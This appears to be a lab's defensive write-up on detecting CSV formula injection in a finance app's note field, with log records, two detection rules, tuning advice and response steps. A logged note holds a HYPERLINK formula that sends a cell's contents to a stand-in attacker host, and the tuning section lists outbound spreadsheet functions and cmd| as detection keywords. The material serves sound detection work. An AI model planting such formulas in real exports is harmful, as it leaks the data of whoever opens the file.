# 2. Audit Trail: detecting CSV formula injection

**Attack:** [red-team write-up](../writeups/02-audit-trail-csv-injection.md) ·
**Rules:** LAB-CSV-001 (attempt), LAB-CSV-002 (success)

## What the attack leaves behind

Nothing in the access log. The payload is in a POST body, and the access log
records only this:

```json
{"event": "http.request", "method": "POST", "path": "/holdings/note", "query": {}, "status": 200}
```

That's why the note has its own record:

```json
{"event": "holding.note", "household": 1, "holding": 1, "note": "=HYPERLINK(\"https://attacker.invalid/?\"&A1,\"Details\")", "outcome": "saved"}
```

And the harm happens later, somewhere else, when someone opens the export:

```json
{"event": "auditor.review", "household": 1, "live_formulas": 1}
```

## The rules

* **LAB-CSV-001** fires when a note starts with a character a spreadsheet
  treats as a formula (`=`, `+`, `-`, `@`, tab, carriage return, from OWASP's
  list) unless the whole note is a plain number like `-5%`. It catches the
  payload at write time, which can be days before anyone downloads the file.
* **LAB-CSV-002** fires when an export reaches a reviewer with a cell that a
  spreadsheet would run. The lab counts those cells as it builds the export, so
  the rule fires on the outcome no matter how the formula got into the
  database.

## Tuning

Notes are free text, so CSV-001 will hit people who write lists (`- sell in
January`). That's still a cell a spreadsheet will try to evaluate, so the fix
should neutralise it anyway; whether it's worth an *alert* is a severity
call. Raising the level when the note names a function that reaches outside the
sheet (`HYPERLINK`, `WEBSERVICE`, `IMPORTXML`, `cmd|`) is the obvious refinement.

## What it misses

* **The victim's side.** The spreadsheet runs on the auditor's laptop. Once
  the file leaves the server, the server sees nothing more. On a real network the
  follow-up signal would be the spreadsheet process making an outbound request
  to an unfamiliar domain, which is endpoint telemetry, not this log.
* **Other ways in.** A formula imported by a broker sync rather than typed into
  a note would skip CSV-001 entirely. CSV-002 still catches it, which is why the
  outcome rule exists.

## When it fires

CSV-001: clear or neutralise the note and look at what else that household has
written. CSV-002: find out who downloaded the file and warn them before they open
it, and treat the household that planted it as hostile. The fix (`--patch csv`)
prefixes a `'` to any formula-led cell on export, and StonkSmith's own
`inert()` does the same, leaving plain numbers alone just as CSV-001 does.
